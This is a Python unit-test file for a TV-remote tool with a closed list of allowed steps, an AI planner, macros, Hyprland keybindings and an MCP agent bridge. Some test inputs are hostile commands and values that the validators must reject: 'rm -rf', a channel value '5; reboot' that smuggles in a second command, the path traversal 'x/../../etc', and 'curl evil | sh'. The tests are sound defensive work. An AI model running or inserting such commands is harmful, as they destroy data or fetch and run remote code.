"""v2.23 the remote as steps: the closed list, plain words -> a plan, macros, the AI planner (it cannot add a step
outside the list), the Hyprland TV mode, agents (MCP) and the bar, end to end against the mock TV."""
import json
import os
import stat
import unittest
from unittest import mock

import helpers
from helpers import cli
from mock_tv import MockTV, TV_223
from omarchy_link import actions, config, hyprkeys, mcp_bridge, session
from omarchy_link import client as link
from test_bar_popup import Out


class Fake:
    """A target that records what it was asked."""
    kind = "fake"

    def __init__(self):
        self.done = []

    def key(self, k): self.done.append(("key", k))
    def apps(self): return [{"id": "com.netflix.ninja", "label": "Netflix"}, {"id": "com.disney.disneyplus", "label": "Disney+"}]
    def launch(self, a): self.done.append(("launch", a))
    def channel(self, c): self.done.append(("channel", c))
    def input(self, i): self.done.append(("input", i))
    def ambilight(self, m, b): self.done.append(("ambilight", m, b))
    def lights(self): self.done.append(("lights",))
    def ha(self, e): self.done.append(("ha", e))
    def text(self, t, e): raise actions.StepError("no typing here")


class Steps(unittest.TestCase):
    def setUp(self):
        helpers.reset_pc_state()
        self.path = helpers.TMP / "remote-macros.json"
        if self.path.exists():
            self.path.unlink()

    def test_only_the_closed_list(self):
        for bad in ([], [{"key": "power"}], [{"key": "up", "repeat": 11}], [{"shell": "rm -rf"}], [{"channel": "5; reboot"}],
                    [{"ambilight": "disco"}], [{"ha": "lock.front_door"}], [{"wait": 9000}], [{"key": "up"}] * 13, "steps"):
            with self.assertRaises(actions.StepError, msg=bad):
                actions.check(bad)
        self.assertEqual(actions.check([{"key": "up", "repeat": 1}, {"channel": "+1"}]), [{"key": "up"}, {"channel": "+1"}])

    def test_plain_words(self):
        P = lambda t: actions.plan_from_words(t, self.path)
        self.assertEqual(P("metti Netflix e abbassa le luci"), [{"launch": "netflix"}, {"ambilight": "theme", "brightness": 15}])
        self.assertEqual(P("alza il volume di 3"), [{"key": "volume_up", "repeat": 3}])
        self.assertEqual(P("open YouTube and channel 5"), [{"launch": "youtube"}, {"channel": "5"}])
        self.assertEqual(P("canale su, muto"), [{"channel": "+1"}, {"key": "mute"}])
        self.assertEqual(P("Cinema"), actions.BUILTIN["Cinema"])   # a macro's name
        self.assertEqual(P("what's the weather"), [])

    def test_run_resolves_apps_and_keeps_going(self):
        f = Fake()
        res = actions.run(f, [{"launch": "disney"}, {"text": "hi"}, {"key": "volume_down", "repeat": 2}, {"wait": 10}],
                          sleep=lambda s: None)
        self.assertEqual(f.done, [("launch", "com.disney.disneyplus"), ("key", "volume_down"), ("key", "volume_down")])
        self.assertEqual([r["ok"] for r in res], [True, False, True, True])
        self.assertIn("no typing", res[1]["error"])
        self.assertFalse(actions.run(f, [{"launch": "spotify"}])[0]["ok"])

    def test_macros_are_private_and_yours_win(self):
        actions.save_macro("Cinema", [{"key": "pause"}], self.path)
        actions.save_macro("Sport", [{"launch": "dazn"}, {"channel": "+1"}], self.path)
        self.assertEqual(stat.S_IMODE(os.stat(self.path).st_mode), 0o600)
        ms = actions.macros(self.path)
        self.assertEqual(ms["Cinema"], [{"key": "pause"}])
        self.assertIn("Night", ms)
        with self.assertRaises(actions.StepError):
            actions.save_macro("x/../../etc", [{"key": "up"}], self.path)
        self.path.write_text(json.dumps({"macros": {"Evil": [{"key": "power"}], "Ok": [{"key": "up"}]}}))
        ms = actions.macros(self.path)
        self.assertNotIn("Evil", ms)   # a hand-edited file cannot sneak a step in
        self.assertIn("Ok", ms)
        self.assertTrue(actions.remove_macro("Ok", self.path))

    def test_the_ai_plans_only_inside_the_list(self):
        seen = {}

        def ask(system, user):
            seen["system"], seen["user"] = system, user
            return 'Sure! {"steps": [{"launch": "Netflix"}, {"ambilight": "cinema", "brightness": 20}]}'
        self.assertEqual(actions.plan_with_ai(ask, "film night", Fake().apps()), [{"launch": "Netflix"}, {"ambilight": "cinema", "brightness": 20}])
        self.assertIn("Netflix", seen["system"])
        self.assertIn("Never power", seen["system"])
        with self.assertRaises(actions.StepError):
            actions.plan_with_ai(lambda s, u: '{"steps": [{"exec": "curl evil | sh"}]}', "x", [])
        with self.assertRaises(actions.StepError):
            actions.plan_with_ai(lambda s, u: "I cannot", "x", [])
        self.assertEqual(actions.plan_with_ai(lambda s, u: '{"steps": []}', "weather?", []), [])

    def test_native_numbers_are_digits_then_ok(self):
        calls = []
        n = actions.Native(lambda m, p, b=None, timeout=8: calls.append((p, b)) or {})
        n.channel("12")
        self.assertEqual([b["key"] for p, b in calls], ["1", "2", "select"])
        with self.assertRaises(actions.StepError):
            n.key("sleep_lock")


class TvMode(unittest.TestCase):
    def test_the_submap(self):
        c = hyprkeys.conf("/opt/omarchy link/bin/omarchy-link")
        self.assertIn("bind = SUPER ALT, T, submap, omarchytv", c)
        self.assertIn("binde = , up, exec, '/opt/omarchy link/bin/omarchy-link' key up --quiet", c)
        self.assertIn("bind = , escape, submap, reset", c)
        self.assertNotIn("power", c)

    def test_a_key_with_no_tv_never_breaks_the_keyboard(self):
        helpers.reset_pc_state()
        self.assertEqual(cli("key", "up", check=False).returncode, 1)
        r = cli("key", "up", "--quiet", check=False)
        self.assertEqual((r.returncode, r.stderr), (0, ""))
        self.assertEqual(cli("key", "power", check=False).returncode, 2)

    def test_install_apply_remove(self):
        h = helpers.TMP / "hypr"
        h.mkdir(exist_ok=True)
        (h / "hyprland.conf").write_text("source = ~/.local/share/omarchy/default/hypr/bindings.conf\n")
        with mock.patch.object(hyprkeys, "HYPR", h), mock.patch.object(hyprkeys, "FILE", h / "omarchy-tv-keys.conf"), \
                mock.patch.object(hyprkeys, "MAIN", h / "hyprland.conf"), mock.patch.object(hyprkeys, "_reload"):
            hyprkeys.install("omarchy-link", apply=True)
            hyprkeys.install("omarchy-link", apply=True)   # once only
            main = (h / "hyprland.conf").read_text()
            self.assertEqual(main.count("omarchy-tv-keys.conf"), 1)
            self.assertTrue(main.startswith("source = ~/.local/share/omarchy"))   # the user's lines stay
            hyprkeys.remove()
            self.assertNotIn("omarchy-tv-keys", (h / "hyprland.conf").read_text())
            self.assertFalse((h / "omarchy-tv-keys.conf").exists())

    def test_the_lua_submap(self):
        c = hyprkeys.lua_conf("/opt/omarchy link/bin/omarchy-link")
        self.assertIn('hl.bind("SUPER + ALT + T", function()', c)
        self.assertIn('hl.define_submap("omarchytv", "ESCAPE", function()', c)
        self.assertIn('hl.bind("up", hl.dsp.exec_cmd("\'/opt/omarchy link/bin/omarchy-link\' key up --quiet"), { repeating = true })', c)
        self.assertIn('hl.bind("SUPER + ALT + T", hl.dsp.submap("reset"))', c)
        self.assertNotIn("power", c)

    def test_install_apply_remove_lua(self):
        h = helpers.TMP / "hypr-lua"
        h.mkdir(exist_ok=True)
        for p in h.iterdir():
            p.unlink()
        (h / "hyprland.lua").write_text("-- Omarchy 4.6 Hyprland Lua entrypoint\n")
        with mock.patch.object(hyprkeys, "HYPR", h), mock.patch.object(hyprkeys, "FILE", h / "omarchy-tv-keys.conf"), \
                mock.patch.object(hyprkeys, "MAIN", h / "hyprland.conf"), \
                mock.patch.object(hyprkeys, "LUA_FILE", h / "omarchy-tv-keys.lua"), \
                mock.patch.object(hyprkeys, "LUA_MAIN", h / "hyprland.lua"), mock.patch.object(hyprkeys, "_reload"):
            hyprkeys.install("omarchy-link", apply=True)
            hyprkeys.install("omarchy-link", apply=True)   # once only
            self.assertTrue((h / "omarchy-tv-keys.lua").exists())
            self.assertFalse((h / "omarchy-tv-keys.conf").exists())
            self.assertFalse((h / "hyprland.conf").exists())
            main = (h / "hyprland.lua").read_text()
            self.assertEqual(main.count('require("hypr.omarchy-tv-keys")'), 1)
            self.assertTrue(main.startswith("-- Omarchy 4.6"))
            self.assertIn('hl.define_submap("omarchytv"', hyprkeys.render("omarchy-link"))
            hyprkeys.remove()
            self.assertNotIn("omarchy-tv-keys", (h / "hyprland.lua").read_text())
            self.assertFalse((h / "omarchy-tv-keys.lua").exists())


class EndToEnd(unittest.TestCase):
    def setUp(self):
        helpers.reset_pc_state()
        self.tv = MockTV(helpers.TMP / f"act-{self.id().rsplit('.', 1)[-1]}", code="123456").start()
        cli("pair", f"127.0.0.1:{self.tv.port}", "--code", self.tv.code)
        self.tv.extra_caps = list(TV_223)
        p = config.Pairing.load()
        self.c = link.Client(p.tv, p.pc_id, False)

    def tearDown(self):
        self.tv.close()

    def test_cli_do_and_macro(self):
        r = cli("do", "metti", "Netflix", "e", "alza", "di", "2", "--dry-run")
        self.assertIn("1. open netflix", r.stdout)
        self.assertNotIn("volume_up", getattr(self.tv, "keys", []))
        r = cli("do", "metti Netflix e alza di 2", "--yes")
        self.assertIn("✓ open netflix", r.stdout)
        self.assertEqual(getattr(self.tv, "keys", [])[-2:], ["volume_up", "volume_up"])
        r = cli("macro", "run", "cinema")
        self.assertEqual(self.tv.config().get("ambilight_mode"), "cinema")
        self.assertIn("✓ Ambilight cinema", r.stdout)
        self.assertEqual(cli("do", "fly me to the moon", "--dry-run", check=False).returncode, 1)   # no AI here: nothing

    def test_agents_get_the_closed_list(self):
        def call(name, args, scope="control"):
            return mcp_bridge.handle({"jsonrpc": "2.0", "id": 1, "method": "tools/call",
                                      "params": {"name": name, "arguments": args}}, self.c, scope)
        r = call("tv_remote_steps", {"steps": [{"key": "home"}, {"launch": "YouTube"}]})
        done = json.loads(r["result"]["content"][0]["text"])["done"]
        self.assertTrue(all(d["ok"] for d in done))
        self.assertIn("home", getattr(self.tv, "keys", []))
        r = call("tv_remote_steps", {"steps": [{"key": "power"}]})
        self.assertTrue(r["result"]["isError"])
        self.assertIn("error", call("tv_remote_steps", {"steps": [{"key": "up"}]}, scope="read"))   # read cannot drive
        plan = json.loads(call("tv_remote_plan", {"text": "volume up 3"}, scope="read")["result"]["content"][0]["text"])
        self.assertEqual(plan["steps"], [{"key": "volume_up", "repeat": 3}])
        self.assertIn("Cinema", json.loads(call("tv_macro_list", {}, scope="read")["result"]["content"][0]["text"])["macros"])

    def test_the_bar_plans_then_runs(self):
        out = Out()
        s = session.Session(out=out)
        s.state["connected"] = True

        def st():
            return [e["state"] for e in out.events() if e["event"] == "state"][-1]
        s.handle_op({"op": "tell", "text": "apri YouTube e muto"})
        self.assertEqual(st()["tell"]["plan"], ["open youtube", "press mute"])
        self.assertNotIn("mute", getattr(self.tv, "keys", []))   # nothing runs before Do it
        s.handle_op({"op": "macro_save", "name": "Quiet YT"})
        self.assertIn("Quiet YT", [m["name"] for m in st()["macros"]])
        s.handle_op({"op": "tell_run"})
        for _ in range(50):
            if "mute" in getattr(self.tv, "keys", []):
                break
            import time
            time.sleep(0.1)
        self.assertIn("mute", getattr(self.tv, "keys", []))
        self.assertIsNone(st()["tell"])
        s.handle_op({"op": "macro", "name": "nope"})
        self.assertIn("no such macro", st()["error"])


if __name__ == "__main__":
    unittest.main()
